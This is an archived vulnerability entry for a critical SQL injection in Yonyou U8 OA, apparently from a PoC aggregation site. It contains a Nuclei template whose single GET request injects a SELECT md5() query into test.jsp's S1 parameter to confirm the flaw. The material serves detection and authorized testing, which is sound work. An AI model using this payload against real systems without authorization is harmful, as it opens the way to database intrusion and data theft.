---
title: 'yonyou-u8-oa-sqli: Yonyou U8 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友U8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-oa-sqli.yaml
biupoc_url: https://poc.biu.life/ti/YOzX2I_JO7ET8H9a3wQWv214noUbBNjhLkpuohu41NdNivtEeRy_IU6ycFHPFGSKlFubWfNt9MsHJDy7ho6eRQY
references:
- https://www.cnblogs.com/pursue-security/p/17685261.html
- https://s4e.io/tools/yonyou-u8-sql-injection-scanner
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-u8-cloud-ExportUfoFormatAction-sqli.yaml
- https://dev.to/sharon_42e16b8da44dabde6d/cve-alert-sql-injection-in-yonyou-grp-u8-patch-now-1kcc
- https://www.tencentcloud.com/document/product/627/38435
- https://s4e.io/tools/yonyou-u8-grp-sql-injection-detection-scanner
- https://vulners.com/cnvd/CNVD-2022-31182
---

# yonyou-u8-oa-sqli: Yonyou U8 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YOzX2I_JO7ET8H9a3wQWv214noUbBNjhLkpuohu41NdNivtEeRy_IU6ycFHPFGSKlFubWfNt9MsHJDy7ho6eRQY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友U8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Yonyou U8 contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: yonyou-u8-oa-sqli

info:
  name: Yonyou U8 - SQL Injection
  author: ritikchaddha
  severity: critical
  description: Yonyou U8 contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - http://wiki.peiqi.tech/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20U8%20OA%20test.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
    - https://www.tencentcloud.com/document/product/627/38435
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
  metadata:
    max-request: 1
  tags: yonyou,oa,sqli,vuln
variables:
  num: "999999999"

http:
  - method: GET
    path:
      - '{{BaseURL}}/yyoa/common/js/menu/test.jsp?doType=101&S1=(SELECT%20md5({{num}}))'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{{md5({{num}})}}'

      - type: status
        status:
          - 200
# digest: 4a0a004730450221008e89c7a1bc159bdff01fa3e4b0662e5683ef9cd51c73226d42a91898f2837b4b022033aaf71fbd633035b3060f4481cd88554891350c15c1a910d8562975fe5b1af4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yonyou-u8-oa-sqli-yonyou-u8-sql-injection.yaml`](../../pocs/2025/2025_yonyou-u8-oa-sqli-yonyou-u8-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-oa-sqli.yaml
- https://www.cnblogs.com/pursue-security/p/17685261.html
- https://s4e.io/tools/yonyou-u8-sql-injection-scanner
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-u8-cloud-ExportUfoFormatAction-sqli.yaml
- https://dev.to/sharon_42e16b8da44dabde6d/cve-alert-sql-injection-in-yonyou-grp-u8-patch-now-1kcc
- https://www.tencentcloud.com/document/product/627/38435
- https://s4e.io/tools/yonyou-u8-grp-sql-injection-detection-scanner
- https://vulners.com/cnvd/CNVD-2022-31182
